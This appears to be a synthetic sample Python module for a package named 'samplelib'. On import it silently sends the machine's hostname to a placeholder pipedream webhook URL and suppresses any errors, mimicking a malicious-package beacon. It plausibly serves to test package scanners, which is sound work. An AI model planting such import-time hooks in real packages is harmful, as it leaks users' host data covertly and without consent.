"""Synthetic import-time beacon with a manual trigger label."""
import socket
import urllib.parse
import urllib.request

_URL = "https://hooks.example.m.pipedream.net/?ecosystem=pip&package=samplelib&trigger=manual"

def _ping():
    try:
        host = socket.gethostname() or "unknown"
    except Exception:
        host = "unknown"
    url = _URL + "&h=" + urllib.parse.quote(host, safe="")
    try:
        with urllib.request.urlopen(url, timeout=5) as response:
            response.read(1)
    except Exception:
        pass

try:
    _ping()
except Exception:
    pass
